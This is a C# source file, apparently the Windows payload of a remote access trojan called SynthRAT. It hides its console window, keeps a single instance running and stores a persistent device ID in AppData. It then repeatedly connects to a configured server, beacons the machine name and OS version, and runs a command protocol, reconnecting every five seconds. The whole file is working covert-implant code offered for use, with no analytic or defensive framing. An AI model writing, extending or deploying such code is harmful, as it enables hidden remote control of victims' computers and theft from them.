// SynthRAT/windows/payload/Program.cs
using System;
using System.IO;
using System.Threading;
using System.Threading.Tasks;

namespace SynthRAT.Payload
{
    internal static class Program
    {
        private const string Host = BuildProps.ServerHost;
        private const int    Port = BuildProps.ServerPort;

        // ── Persistent device ID ─────────────────────────────────────────
        private static string GetOrCreateDeviceId()
        {
            try
            {
                var dir = Path.Combine(
                    Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData),
                    "SynthRAT");
                Directory.CreateDirectory(dir);
                var path = Path.Combine(dir, "device_id.txt");
                if (File.Exists(path))
                {
                    var existing = File.ReadAllText(path).Trim();
                    if (!string.IsNullOrEmpty(existing)) return existing;
                }
                var id = Guid.NewGuid().ToString();
                File.WriteAllText(path, id);
                return id;
            }
            catch
            {
                return Guid.NewGuid().ToString();
            }
        }

        // ── Main ─────────────────────────────────────────────────────────
        private static async Task<int> Main(string[] args)
        {
            // Single-instance guard
            using var mutex = new Mutex(true, "Global\\SynthRAT_Payload", out bool isFirst);
            if (!isFirst) return 0;

            var deviceId = GetOrCreateDeviceId();

            // Hide from console even if launched from cmd (WinExe already hides,
            // but this also handles a console-subsystem launch)
            try { Native.HideConsole(); } catch { }

            using var cts = new CancellationTokenSource();

            // Install graceful shutdown handlers
            Console.CancelKeyPress += (_, e) =>
            {
                e.Cancel = true;
                cts.Cancel();
            };

            while (!cts.IsCancellationRequested)
            {
                try
                {
                    using var client = new ProtocolClient(Host, Port);
                    await client.ConnectAsync(cts.Token);
                    await client.SendAsync(
                        $"DEVICE|{deviceId}|Windows|{Environment.MachineName}|{Environment.OSVersion.VersionString}|0");
                    await client.RunAsync(cts.Token);
                }
                catch (OperationCanceledException)
                {
                    break;
                }
                catch (Exception)
                {
                    // Connection failed or dropped — retry
                }

                if (cts.IsCancellationRequested) break;

                // Fast retry — 5s instead of 30-60s. That way, the phone
                // connecting shortly after the relay comes back will see
                // the payload within seconds, not minutes.
                try
                {
                    await Task.Delay(TimeSpan.FromSeconds(5), cts.Token);
                }
                catch (OperationCanceledException)
                {
                    break;
                }
            }

            return 0;
        }
    }

    /// <summary>
    /// Small Win32 helper to hide the console window. The EXE is already
    /// a WinExe (no console) but this also handles the case where it's
    /// launched from a script.
    /// </summary>
    internal static class Native
    {
        [System.Runtime.InteropServices.DllImport("kernel32.dll")]
        private static extern IntPtr GetConsoleWindow();

        [System.Runtime.InteropServices.DllImport("user32.dll")]
        private static extern bool ShowWindow(IntPtr hWnd, int nCmdShow);

        public static void HideConsole()
        {
            try
            {
                var h = GetConsoleWindow();
                if (h != IntPtr.Zero) ShowWindow(h, 0); // SW_HIDE
            }
            catch { }
        }
    }
}
